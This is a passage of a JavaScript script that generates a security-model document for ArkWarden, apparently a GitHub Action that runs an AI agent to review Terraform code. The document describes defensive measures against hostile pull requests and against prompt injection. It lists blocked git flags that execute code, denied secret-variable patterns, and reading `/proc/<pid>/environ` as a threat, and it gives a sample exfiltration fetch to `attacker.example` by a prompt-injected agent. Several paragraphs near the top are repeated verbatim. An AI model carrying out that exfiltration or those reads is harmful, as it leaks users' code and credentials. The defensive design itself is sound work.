    "provider plugins, which is code execution, so they are **not run**, and every surface that would",
    'report them says "not run" rather than a pass.',
  );
  lines.push("");
  lines.push(
    "The Cloud run-context cannot set the setup, post-checkout and pre-push scripts, `env_allowlist`,",
    "`shell` or `push`: a response that sets any of them is ignored with a warning, and `shell` and `push`",
    "come only from the workflow's inputs. Nothing the network returns runs code on the runner or widens",
    "what the agent may do.",
  );
  lines.push("");
  lines.push(
    "On a pull request **from a fork** (or a comment from someone who is not a collaborator) the checked-out",
    "Terraform is read by the static scanners only. `terraform init`, `validate` and `plan` load the tree's",
    "provider plugins, which is code execution, so they are **not run**, and every surface that would",
    'report them says "not run" rather than a pass.',
  );
  lines.push("");
  lines.push(
    "The Cloud run-context cannot set the setup, post-checkout and pre-push scripts, `env_allowlist`,",
    "`shell` or `push`: a response that sets any of them is ignored with a warning, and `shell` and `push`",
    "come only from the workflow's inputs. Nothing the network returns runs code on the runner or widens",
    "what the agent may do.",
  );
  lines.push("");
  lines.push(
    "On a pull request **from a fork** (or a comment from someone who is not a collaborator) the checked-out",
    "Terraform is read by the static scanners only. `terraform init`, `validate` and `plan` load the tree's",
    "provider plugins, which is code execution, so they are **not run**, and every surface that would",
    'report them says "not run" rather than a pass.',
  );
  lines.push("");
  lines.push(
    "Repository **lifecycle hooks** (the setup, post-checkout and pre-push scripts in the repo's settings)",
    "run in that same sandbox, because after `checkout_pr` on a fork PR a hook like `pnpm test` runs the",
    "contributor's code. Inside it the environment is filtered exactly as for the shell tool (a variable",
    "the hook needs must be on the repo's env allowlist), `.git` is read-only, the container daemon",
    "sockets (Docker, Podman, containerd, CRI-O) are masked, and the runner's file-command directory is",
    "hidden, so `$GITHUB_ENV` / `$GITHUB_OUTPUT` writes do not reach later steps. A hook that commits,",
    "edits git config or starts containers fails there, and one that exports to later steps is silently",
    "lost — do that work in a workflow step before the action instead. A runner that cannot sandbox",
    "skips the hook with a warning.",
  );
  lines.push("");
  lines.push(
    "The eager dependency install runs a repository's own code (lifecycle scripts, a pnpmfile, a Yarn release",
    "file or plugin, a `setup.py` or build backend, path and VCS dependencies), so the Action decides by trust and",
    "never by reading the manifests. On an untrusted tree (a fork's pull request, a comment from a",
    "non-collaborator) no dependencies are installed at all: the install is reported as not run, and so is",
    "anything that needs the dependencies, which is neither a pass nor a failure. On any other tree every install",
    "command runs in the sandbox above, with the same PID namespace, privilege drop, filtered environment (no",
    "tokens), fenced runner files and the Action's data dir, and the network left open for the registry, so what a",
    "manifest triggers runs where the agent's own shell commands already run. A runner that cannot sandbox skips",
    "the install and says so, unless `shell: enabled` already gives the tree an unsandboxed shell.",
  );
  lines.push("");
  lines.push(
    "The package managers' own switches stay on as a second layer, never the first: unless `shell: enabled` the",
    "Node install passes `--ignore-scripts` (and `--ignore-pnpmfile` to pnpm; Yarn 2+ takes `--mode=skip-build`",
    "and `YARN_ENABLE_SCRIPTS=0` instead), and the Python install takes wheels only (`--only-binary=:all:`, also",
    "set for `pipenv` and `poetry`), skips an install that would build the repository's own project (`pip install .`,",
    "`-e .`) and installs `poetry` without the root project.",
  );
  lines.push("");
  lines.push(
    "The trust is checked again as each install command starts, not only when the install is planned: if",
    "`checkout_pr` marks the tree untrusted (a fork's pull request) while an install is running, no further command",
    "starts, the rest is reported as not run, and `checkout_pr` waits for the command already running before it checks",
    "out the fork's code. Provisioning the package manager is part of the install and obeys the same rules: it never",
    "starts inside the repository (version probes and `corepack` run from the run's temp directory, so a repository's",
    "`yarnPath` or `.npmrc` is not honoured), the declared manager must be a known name at a plain version (a range,",
    "URL or path is not provisioned), `npm install -g` runs with `--ignore-scripts` and no user npm config, and in the",
    "sandbox, which cannot write the shim directory, a manager that is not already on the runner is reported as not run.",
    "The `pip install` that provides `pipenv` or `poetry` follows the same rules: it runs from the run's temp directory",
    "(a repository's `pip.conf` or local files are out of reach), with `--isolated` and no pip config file, so no",
    "`PIP_*` variable or user config can change where it installs from, and only wheels (`--only-binary=:all:`).",
  );
  lines.push("");
  lines.push(
    "The MCP `git` tool spawns git *outside* that namespace sandbox, so it enforces its own gate: in",
    "every mode except `shell: enabled`, it runs only a fixed list of subcommands, the ones that read",
    "the repository or change it locally (`status`, `log`, `diff`, `add`, `commit`, `checkout`, `merge`,",
    "…); anything else, `remote` and `config` included, is refused. In particular,",
    "subcommands and flags that execute code (`rebase --exec`,",
    "`bisect run`, `config` hook/filter/alias drivers, `difftool`/`mergetool`, `submodule`,",
    "`filter-branch`, `--exec`/`--extcmd`/`--upload-pack`/`--receive-pack`, `grep -O`) or write arbitrary",
    "files natively (`--output`, `--output-directory`, `-o<path>`, `--export-marks`, `apply --unsafe-paths`)",
    "are refused, in every spelling git accepts, including abbreviations such as `--uplo=`. So is anything",
    "that would make it *read* outside the repository: a path operand or option value that is absolute, has",
    "a `..` segment or resolves through a symlink to outside it, and the options that name a file to read",
    "(`--no-index`, `--file`, `--pathspec-from-file`, `--exclude-from`, `commit -F`, `grep -f`, …), including",
    "inside a bundle of short options. Subcommands",
    "that write to a caller-chosen destination by other means (`checkout-index --prefix`, `bundle create`,",
    "`worktree add`, `fast-export`/`fast-import`, `init`), that can print a stored credential (`credential`),",
    "or that shell out to a program the caller names (`instaweb`, `send-email`, `ls-remote`, `archive`, the",
    "`svn`/`p4` bridges) are refused as whole subcommands — `bundle` takes its destination as a positional",
    "argument, so no list of flags could catch it. The tool also runs git with hooks disabled and the user",
    "and system git config ignored, since its spawn sits outside the sandbox. That holds in **every** mode,",
    "`shell: enabled` included: a hook that an earlier workflow step pointed `core.hooksPath` at (a husky or lefthook",
    "install) would otherwise run in the action's own PID namespace and could read `/proc/<pid>/environ`. The same",
    "goes for the git calls the engine makes itself. Both pin the program-naming keys of the repository's `.git/config`",
    "on the command line, where they win over the repository file (`core.fsmonitor`, `core.sshCommand`, credential",
    "helpers, signing programs, editors, the pager, `diff.external`), and accept only the `https` transport",
    "(`GIT_ALLOW_PROTOCOL`) with no proxy program. Programs that a repository names in a subsection of its own",
    "(a `filter.<name>` clean, smudge or process, a `diff.<name>` textconv or command, a `merge.<name>` driver, in the",
    "repository's configuration or a file it includes) are found before each call and replaced for that call with a",
    "pass-through or nothing, and `diff`, `log` and `show` run with `--no-ext-diff --no-textconv`; a file whose merge",
    "driver the repository defines therefore conflicts instead of being merged by it. Tests plant a hook, a",
    "`core.fsmonitor` program, a filter (one of them in an included file), a textconv, a diff command, `diff.external` and a",
    "merge driver, and assert that none runs during the engine's add, status, diff, log, show, commit, checkout and",
    "merge; the other pinned keys are asserted as pins, not by running a program. A program named by a key outside",
    "these families is not",
    "neutralised. Repository hooks run only inside the sandboxed shell.",
    "In `restricted` mode the sandboxed shell tool remains",
    "the sanctioned way to run such commands, inside the namespace and the stripped environment.",
    "`git_fetch` and `push_branch` authenticate to the remote by name, so each first checks that the",
    "remote still points at the repository setup named, and refuses if it does not.",
  );
  lines.push("");
  lines.push(
    "The MCP **file** tools run outside that namespace too, so every path the agent supplies — the feed",
    "`read_findings` / `ingest_external_findings` reads, the `output_path` that `terraform_emit_sarif`,",
    "`_evidence`, `_oscal` and the cost report write — is confined to the workspace before it is opened",
    "(`resolveWithinCwd`). Confinement resolves symlinks rather than comparing strings: the workspace *is*",
    "the pull request's checkout, so a link inside it is content the PR author wrote, and a lexical check",
    "alone would accept `feeds/secret.json` where `feeds` is a committed symlink pointing at the runner's",
    "filesystem — the arbitrary read (findings) or write (SARIF) the guard exists to prevent. A symlink",
    "that leaves the workspace is refused even when it was innocent, because that direction is",
    "indistinguishable from the attack.",
  );
  lines.push("");
  lines.push("### Runner isolation (your responsibility, not ArkWarden's)");
  lines.push("");
  lines.push(
    "The sandbox bounds what the agent's shell can reach *within a job*. The isolation of the job itself",
    "belongs to the runner, and ArkWarden cannot enforce it from inside:",
  );
  lines.push("");
  lines.push(
    "- **GitHub-hosted runners** are ephemeral, single-use VMs destroyed after the job. Nothing survives",
    "  into another run, and no action is needed — this is the recommended configuration.",
    "- **Self-hosted runners** are reused by default. The workspace, tool caches, Docker images, and any",
    "  credentials on the host persist between jobs and are shared with every other workflow that runs",
    "  there. The in-job sandbox does not change that.",
  );
  lines.push("");
  lines.push(
    "If you run ArkWarden on self-hosted infrastructure, prefer **ephemeral (just-in-time) runners** or",
    "**container jobs** so each run starts from a clean host, and avoid placing long-lived cloud",
    "credentials on a runner shared with untrusted workflows. ArkWarden itself never needs cloud write",
    "credentials — a read-only plan role in the separate credentials job is enough for the plan-backed gates,",
    "and the agent job needs none.",
    "",
    "Ephemeral runners also close what ArkWarden cannot: the action does not restore `.git/config`, `.git/hooks` or the",
    "workspace at the end of a run (a planted `commondir` would defeat any such restore), so on a reused runner a",
    "checkout one run left behind is still there for the next. Do not rely on a self-hosted runner being clean.",
  );
  lines.push("");
  lines.push("### The agent never sees a secret");
  lines.push("");
  lines.push(
    "No shell mode exposes a credential. `restricted` passes a default-deny allowlist of known-safe vars;",
    "`enabled` widens the *command* surface and passes non-secret vars through, but still denies every",
    "secret-bearing name (`*_KEY`/`*_SECRET`/`*_TOKEN`/`*_PASSWORD`/`*_CREDENTIAL`, plus the",
    "`ACTIONS_ID_TOKEN_REQUEST_*`, `TF_TOKEN_*` and `GIT_CONFIG_VALUE_*` families the suffix rules miss).",
    "The OIDC minting credentials are never in the environment of the process that runs the model, in every",
    "mode (see below). Native code execution",
    "is denied on both agent harnesses, so the env-filtered MCP shell is the only shell; git authenticates",
    "over an ASKPASS helper rather than the environment; and module-fetch/registry credentials are applied",
    "only to the environment of the terraform subprocess the model cannot introspect. On the managed model",
    "path the agent holds a short-lived proxy token — the real provider key stays in the proxy. A var can",
    "still be opted back in deliberately via the repo's env allowlist.",
  );
  lines.push("");
  lines.push(
    "The Cloud run token (the short-lived bearer Cloud mints for one run) does not outlive the run: the",
    "action's post step revokes it with `POST /api/runtime/run-token/revoke`, authenticated by the token",
    "itself, which revokes that token and no other: each job revokes its own, and a sibling job's token is not",
    "affected. This covers a run token minted in the same",
    "job and one a separate identity job passed in as `api_token`. An org `api_token` is not a run token,",
    "so Cloud answers 404 and it stays valid. A 404, a 401 (already revoked) or an error from Cloud is logged",
    "and the run carries on.",
  );
  lines.push("");
  lines.push(
    "A job with `id-token: write` lets anything that reaches the Action's environment mint OIDC tokens for any",
    "audience, an AWS role that trusts your repository included. So the connected workflows are split in two:",
    "a short `identity` job alone holds `id-token: write`, trades it for a run token through Cloud and passes",
    "on only a one-time claim for it, because a job output cannot be masked and the token itself must not cross",
    "the job boundary. The job that runs the model (passed `claim:<id>` as `api_token`) holds `id-token: write`",
    "only to redeem the claim: it names its repository, run and attempt and proves, with its own OIDC token, that",
    "it is part of that run. The action masks the run token it gets back and drops its OIDC request credentials",
    "right away, so nothing after that point, the agent included, can mint a token. Without",
    "`id-token: write` the redemption fails with that instruction; it never falls back to redeeming without proof.",
    "That job acts as the workflow's `GITHUB_TOKEN`, so its `permissions:` are its reach (and",
    "`push: disabled` is refused there, because that token cannot be narrowed to read-only). The examples",
    "therefore set no workflow-wide permissions and give this job only what the run uses. The claim goes only to",
    "the configured Cloud origin, over https, and a redirect is refused rather than followed. See",
    "`examples/terraform-code-review-cloud.yml`. A single job with `id-token: write` (no `claim:`) works where it",
    "may hold a write token: on `push`, `workflow_dispatch`, `schedule` and `repository_dispatch` runs. On a",
    "`pull_request` run Cloud refuses it with `write_permissions_not_allowed_for_event` (anyone who can open a",
    "pull request could otherwise push with that token), so use the split-job form there, or your own `GH_TOKEN`.",
    "A write token is also only given to a run on the default branch: on any other branch Cloud refuses it with",
    "`write_permissions_not_allowed_for_ref`, with the same two ways round it.",
  );
  lines.push("");
  lines.push(
    "Removing a variable from a process (`unsetenv`) does not change `/proc/<pid>/environ`, which keeps showing the",
    "environment the process was started with, and the model's shell is a process of the same user: on a runner",
    "without the Docker sandbox it can read the `environ` of the Action and of every process above it, and mint",
    "tokens from what it finds. So the action's entry point does not rely on unsetting. Its first step, when the",
    "runner has set `ACTIONS_ID_TOKEN_REQUEST_URL` and `ACTIONS_ID_TOKEN_REQUEST_TOKEN`, is to replace its own process",
    "(`process.execve`: the same pid, parent, standard streams, exit code and signals) with a fresh Node.js started",
    "without them, so no process of the run, the one that spawns the model and tools or any ancestor of it, ever",
    "shows them in its `environ`. The new process needs them for the token exchange, the run-token claim and keyless",
    "signing, so the old one hands them over in a `0600` file in a fresh `0700` directory, named by an environment",
    "variable that holds only that path and doubles as the marker that the process is the re-exec (so it cannot",
    "loop). The Action reads the file and deletes it before doing anything else, and keeps the credentials in",
    "memory only; they are never in an environment or an argument list again, and the Action drops that copy when",
    "the redemption or the token exchange is done with it. A job that holds them past that point, a single job with",
    "`id-token: write` that refreshes its installation token or signs keylessly mid-run, keeps them in the Action's",
    "memory, out of reach of the model's shell wherever the kernel does not let a process read a non-descendant's",
    "memory (the default Yama `ptrace_scope` of 1 on mainstream distributions); the split-job form keeps nothing past",
    "the redemption. If the variables are present and the process cannot be replaced (no `process.execve`, no Node.js",
    "executable, an `execve` that fails), the step fails with that reason rather than run with them: it never",
    "continues while they could be read. Windows has no `/proc` and no `execve`, so there the in-process drop is the",
    "whole defence. The Docker sandbox, where it is in use, adds the container boundary on top.",
  );
  lines.push("");
  lines.push(
    "The redemption sends no GitHub credential: the job's `GITHUB_TOKEN` never leaves the runner. The claim id is",
    "visible in the workflow log (for a public repository, to anyone), as are the repository, run and attempt, so",
    "none of them shows who is asking; the redeeming job's own GitHub OIDC token does, because GitHub signs it",
    "and only a job of that run can obtain one. Cloud verifies it (signature, issuer, audience, expiry) and holds",
    "it to the repository, run, attempt, workflow, event and commit the identity job's OIDC token named when the",
    "claim was made. A missing or mismatched token is refused as an unknown claim and counted against the claim.",
    "Cloud then confirms the run itself, with its own GitHub App installation token for your repository: the run",
    "must exist there, be queued or in progress at that attempt, run the same workflow and event (and the same",
    "commit, for push, workflow_dispatch and schedule runs), and have started before the claim was made. The claim",
    "is single use per run attempt, and a third refused redemption burns it. What remains is a job of the same",
    "run: one the workflow's own author put there. An https-only `API_URL` (a non-https one, localhost included,",
    "is refused before anything is sent), no redirects, and a single destination, the configured Cloud origin,",
    "hold the rest down.",
  );
  lines.push("");
  lines.push("### Plans cross the credential boundary redacted");
  lines.push("");
  lines.push(
    "The same split applies to cloud credentials. A plan needs them and the agent must not hold them, so a plan",
    "is always taken in a job that alone holds the cloud role and `id-token: write`, redacted there, and only the",
    "redacted file leaves it. `examples/drift-detect.yml` does this for drift: `arkwarden-refactor redact-plan`",
    "redacts the `terraform show -json` output and the agent reads it through `ARKWARDEN_PLAN_JSON_PATH`. Drift needs",
    "such a plan artifact: the agent never plans live state, and with none the run reports NOT VERIFIED. The raw plan",
    "never leaves the credentialed job, and the job that runs the agent has no cloud credentials and no `id-token`.",
  );
  lines.push("");
  lines.push(
    "`redact-plan` removes every value Terraform marks sensitive (the `sensitive_values`, `before_sensitive`",
    "and `after_sensitive` masks, including nested values and list elements, in `resource_changes`,",
    "`resource_drift`, `planned_values` and `prior_state`), sensitive and unlisted variables, sensitive",
    "outputs, sensitive variable defaults, every `constant_value` in the configuration (a literal in a",
    "resource, nested block, provisioner, module call or output; `references` are kept), provider",
    "configuration expressions, generated import configuration and the text of check problems. A value with",
    "no mask at all is redacted whole, and keys it does not know (at the top level, in `prior_state` and in",
    "`planned_values`) are dropped. The shape is kept, so drift is still reported in full, and a secret that changed reads",
    "`(sensitive value, changed)`. As a second layer a string under a secret-sounding attribute name",
    "(`password`, `*_token`, `private_key`, ...) is redacted even where the provider did not mark it.",
    "It fails and writes nothing on input it cannot read. What it cannot catch is a secret in a value the",
    "provider did not mark sensitive and whose attribute name does not give it away (a password inside",
    "`user_data`, say), so keep the credentialed job's own log and the role's reach small.",
  );
  lines.push("");
  lines.push(
    "The plan job in `examples/remediate-advanced.yml` is the one place a role is assumed. Make the role",
    "read-only plus the state backend, pin its trust policy to the workflow file (`job_workflow_ref`) and the",
    "environment rather than `repo:org/repo:*`, give it a short session, and keep the workflow off pull requests.",
  );
  lines.push("");
  lines.push(
    "Pin the trust policy of every cloud role a workflow assumes. A role that trusts `repo:<org>/<repo>:*` can",
    "be assumed from any job on any branch of the repository, a job that runs the Action included. Pin the `sub`",
    "claim to a GitHub environment (`repo:<org>/<repo>:environment:<name>`), or to the workflow file with the",
    "`job_workflow_ref` claim where your cloud supports it, and keep the plan role read-only. Assume the role in",
    "a job of its own and hand the agent job the redacted plan or the plan bundle, never the credentials. A raw",
    "plan's JSON holds sensitive values in clear, so it stays in the credentialed job and is never uploaded.",
  );
  lines.push("");
  lines.push("### The agent job holds no cloud credentials");
  lines.push("");
  lines.push(
    "A run **fails at start** when its environment holds a cloud credential: `AWS_ACCESS_KEY_ID`,",
    "`AWS_SECRET_ACCESS_KEY`, `AWS_SESSION_TOKEN`, `AWS_PROFILE`, `AWS_ROLE_ARN`, `AWS_WEB_IDENTITY_TOKEN_FILE`,",
    "`AWS_SHARED_CREDENTIALS_FILE`, `AWS_CONFIG_FILE`, `AWS_CONTAINER_CREDENTIALS_FULL_URI`,",
    "`AWS_CONTAINER_CREDENTIALS_RELATIVE_URI`, `AWS_CONTAINER_AUTHORIZATION_TOKEN`,",
    "`AWS_CONTAINER_AUTHORIZATION_TOKEN_FILE`; `ARM_CLIENT_ID`, `ARM_CLIENT_SECRET`, `ARM_CLIENT_CERTIFICATE`,",
    "`ARM_CLIENT_CERTIFICATE_PATH`, `ARM_USE_OIDC`, `ARM_OIDC_TOKEN`, `ARM_OIDC_TOKEN_FILE_PATH`,",
    "`ARM_OIDC_REQUEST_TOKEN`, `ARM_OIDC_REQUEST_URL`, `ARM_ACCESS_KEY`, `ARM_SAS_TOKEN`, `AZURE_CLIENT_ID`,",
    "`AZURE_CLIENT_SECRET`, `AZURE_FEDERATED_TOKEN_FILE`, `AZURE_CLIENT_CERTIFICATE_PATH`, `IDENTITY_ENDPOINT`,",
    "`IDENTITY_HEADER`, `MSI_ENDPOINT`, `MSI_SECRET`; `GOOGLE_CREDENTIALS`, `GOOGLE_APPLICATION_CREDENTIALS`,",
    "`GOOGLE_OAUTH_ACCESS_TOKEN`, `GOOGLE_GHA_CREDS_PATH`, `GOOGLE_CLOUD_KEYFILE_JSON`, `GCLOUD_KEYFILE_JSON`,",
    "`CLOUDSDK_AUTH_ACCESS_TOKEN`, `CLOUDSDK_AUTH_CREDENTIAL_FILE_OVERRIDE`. An unset or blank value does not",
    "count. Settings that name no identity (`AWS_REGION`, `ARM_TENANT_ID`, `ARM_SUBSCRIPTION_ID`,",
    "`GOOGLE_CLOUD_PROJECT`), the model provider's own credentials and the GitHub Actions OIDC request pair the",
    "Action itself uses are not cloud credentials. The check reads the environment only: a self-hosted runner",
    "whose instance role is reached through the metadata service sets no variable and is not seen, so the agent",
    "job must not run on such a runner. A **Bedrock** model authenticates with",
    "`AWS_BEARER_TOKEN_BEDROCK`; AWS access keys in the agent job fail the run. The message names the variables,",
    "never their values.",
  );
  lines.push("");
  lines.push(
    "`terraform_plan` in an Action run **never runs terraform**. It reads a *plan bundle* (`ARKWARDEN_PLAN_BUNDLE_PATH`,",
    "written by `arkwarden-refactor plan-bundle` in the credentials job) and fills the same session fields a plan",
    "would only when the bundle was taken of this very commit and tree; otherwise it skips with",
    "`plan_in_credentials_job`, and the skip is final. The bundle is authenticated by the sha256 digest the plan job",
    "reported (`ARKWARDEN_PLAN_BUNDLE_SHA256`, carried as a job output, not through the artifact) and is read only from",
    "outside every directory the agent can write.",
  );
  lines.push("");
  lines.push(
    "The plan runs in an **approved credentials job** (`examples/remediate-advanced.yml`): a GitHub environment with",
    "required reviewers gates it, it checks out the exact head commit from the Action's `pull-requests` output (never a",
    "branch name), and `arkwarden-refactor plan-preflight` refuses, before any step holds the role, a change that adds",
    'a `data "external"` or `data "terraform_remote_state"` (a pointer at another state location), a provider source or a',
    "module source, or that adds, removes or changes where state lives: a",
    "`terraform { backend }`, `cloud` or OpenTofu `encryption` block, or a `*.tfbackend`, `backend.hcl` or",
    "`backend-config.hcl` file, compared with the base (a block identical to the base's passes). It also refuses a new",
    "or changed file-reading call (`file`, the `file*` hashes, `fileset`, `templatefile`) whose path is not a literal",
    "inside the repository, in configuration or in a template it loads; any `templatestring` in a tree with changes; a",
    "symlink that leads outside the repository; and an added or changed provider setting that can name a program or a",
    "credentials file (`profile`, `shared_config_files`, `shared_credentials_files`, `assume_role_with_web_identity`,",
    "`exec`, `config_path`, `config_paths`, `postrender`, and a `kubernetes` setting that is not a literal object with",
    'plain keys). Where the base already holds a `data "external"`, a',
    '`data "terraform_remote_state"`, such a setting or a file call with a computed path, a change to what feeds it',
    "(variables, `.tfvars` values, locals, module arguments, the blocks it names, and the `for_each` or `count` of its",
    "own block) is refused too, as is a change to a",
    'file it runs. A `data "external"` also refuses any change to a file that is not configuration. A `local_command`',
    'data source or ephemeral resource is judged as a `data "external"`. The `filename` of a `data "local_file"` or',
    '`local_sensitive_file`, and the `source_file` and `source_dir` of a `data "archive_file"`, are judged as file calls.',
    "A `source_dir` that holds Terraform configuration anywhere below it, `.terraform`, `.git` or a link out of the",
    "repository is refused, links followed, because the credentials of the job can be in it. A changed symlink to such a",
    "directory is refused for the same reason.",
    "A value set outside the repository, for",
    "example a `TF_VAR_` variable, is not followed. `plan-bundle` also writes no",
    "bundle when a plan holds one of the job's credential values, as it is or in base64. The preflight reads HCL",
    "and `.tf.json` (and a change under `.terraform/` or `terraform.d/`) and refuses what it cannot read, which includes a",
    'block label written with an escape or a template sequence (Terraform decodes it, so `"ex\\u0074ernal"` is `external`),',
    "a comment that joins two lines of code, and a heredoc whose end is not certain.",
    "When it is given a subdirectory, it also reads the local modules that directory calls elsewhere in the repository, on",
    "both sides, because the plan runs them too. A module in a git submodule is read at the commit each side names, so",
    "the job must check submodules out (`submodules: true`): a called module with no files is refused. It judges only the",
    "files Terraform and OpenTofu load: a name starting with `.` or ending in `~`, or wrapped in `#`, is skipped on both",
    "sides, and OpenTofu's `.tofu` file stands in for its `.tf` twin (each engine is judged on its own view). A backend-config",
    "file under any other name, or one passed only on the command line, is not seen: keep the `init` flags in the",
    "workflow, which a pull request does not control.",
    "`plan-bundle` plans every root, redacts each plan and uploads only the bundle. A separate verdict job with no",
    "cloud role and no model runs `arkwarden-refactor plan-verdict`, which judges the bundle by rule (stateful",
    "destroy/replace against `allow_replace`, blast radius, idempotency), comments on the pull request, sets the",
    "`arkwarden/plan-verdict` status and the `needs-human` label, and takes the pull request out of draft only on a",
    "clean pass. **A pull request opened in a guarded mode stays a draft until that verdict passes**; a run that ends",
    "with a pull request still ready for review puts it back to draft unless its head is a commit a plan covered.",
  );
  lines.push("");
  lines.push(
    "Residual risks, stated plainly. A forced replacement without a deleted resource block is no longer blocked before",
    "the push; the verdict job catches it and the draft state holds it back. In the first run, the equivalence and",
    "plan proofs of a refactor, a dependency update or a deprecated-pattern migration are `proposed — unproven` until",
    "the verdict passes. Redaction cannot catch a secret the provider did not mark sensitive and whose attribute name",
    "does not give it away (see below). The plan job runs the pull request's Terraform with the cloud role: the",
    "environment's reviewers and a role that is read-only plus the state backend are the controls. Required reviewers",
    "on an environment are not available on a private repository on GitHub's Free plan; there the preflight is the",
    "only automated control, so keep the role read-only and the plan job's egress narrow. The preflight is a",
    'list of refused constructs, not an allow-list. It flags, and does not refuse, a new or changed `data "http"` and a',
    "`provider` block that adds or changes an endpoint, proxy or TLS setting (a value held in a variable or local is not",
    "followed): the line is in the job's log and the exit code is unchanged, and the plan job's environment approval",
    "comes before that log exists. What a plan can send out from the credentials job is bounded by",
    "the Terraform egress allow-list `plan-bundle` applies, and by the role being read-only; keep both, and read a pull",
    "request that touches a provider block or adds a data source before approving the environment.",
  );
  lines.push("");
  lines.push(
    "The agent's web fetch is denied unless the URL's host is on an allow-list: the Terraform and OpenTofu",
    "registries, the cloud and scanner documentation hosts, and anything the workflow adds with",
    "`web_fetch_allow`. Web search is off. A refused host is logged, so a prompt-injected fetch of",
    "`https://attacker.example/?d=<your code>` fails instead of carrying the code out.",
  );
  lines.push("");
  lines.push("## Supply chain");
  lines.push("");
  lines.push(
    "**Your SHA pin holds all the way down.** Pinning `uses: arkwarden-io/arkwarden-refactor@<sha>` fixes the action, but the",
    "action also fetches an agent CLI at runtime — so that download is pinned and verified too. The",
    "version comes from the Action's own `package.json` and **must be an exact version** (a range is",
    "rejected outright, not silently resolved), and the downloaded tarball is checked against the digest",
    "the registry published for that exact version (`dist.integrity`, or `dist.shasum` where that is all",
    "a registry offers) **before it is unpacked**. A mismatch — or a registry that publishes no digest at",
    "all — fails the run rather than executing unverified code. ArkWarden also refuses to install a",
    "toolchain by piping a remote script into a shell; that path requires explicit opt-in via",
    "`ARKWARDEN_ALLOW_REMOTE_INSTALL_SCRIPT`.",
  );
  lines.push("");
  lines.push(
    "The CLI's platform binary packages follow the same rule. They are downloaded on every run and never",
    "restored from the Actions cache (its restore unpacks the archive before any digest can be checked):",
    "each tarball is verified against the registry's digest and then extracted afresh.",
  );
  lines.push("");
  lines.push(
    "CI workflows run with least-privilege tokens and SHA-pinned third-party actions. Each release ships",
    "a CycloneDX SBOM (`arkwarden.cdx.json`) alongside a signed build-provenance attestation",
    "(`npm publish --provenance` + `actions/attest-build-provenance`), so a downstream scanner can answer",
    '"does the new CVE in package X affect ArkWarden?" without cloning the repo. The SBOM also carries a',
    "detached **Ed25519** signature (`arkwarden.cdx.json.sig`, public key + fingerprint in the sibling",
    "`.sig.json`) so the inventory is verifiable offline with only the public key — the same primitive as",
    "`arkwarden-refactor verify-evidence`. The guardrail surface itself is covered by the unit and contract",
    "suites, gated on every PR. A Stryker mutation-testing workflow (`.github/workflows/mutation.yml`)",
    "runs weekly to check those tests actually CATCH a broken guardrail. Its score is not yet claimed as",
    "a control: see the non-claim in `ASSURANCE_CASE.md` section 4.",
  );
  lines.push("");
  lines.push("---");
  lines.push("");
  lines.push(
    "_Maintained on the ArkWarden docs site as the fuller narrative; this in-repo copy is the",
    "source-generated guardrail reference._",
  );

  return `${lines.join("\n")}\n`;
}

// pathToFileURL (not a `file://${argv[1]}` template) so the check also works
// on Windows, where argv[1] is a backslashed path with a drive letter.
const isDirectRun = process.argv[1] && import.meta.url === pathToFileURL(process.argv[1]).href;
if (isDirectRun) {
  const outPath = join(scriptDir, "..", "docs", "security-model.md");
  writeFileSync(outPath, renderSecurityModelDoc());
  process.stdout.write(`wrote ${outPath}\n`);
}
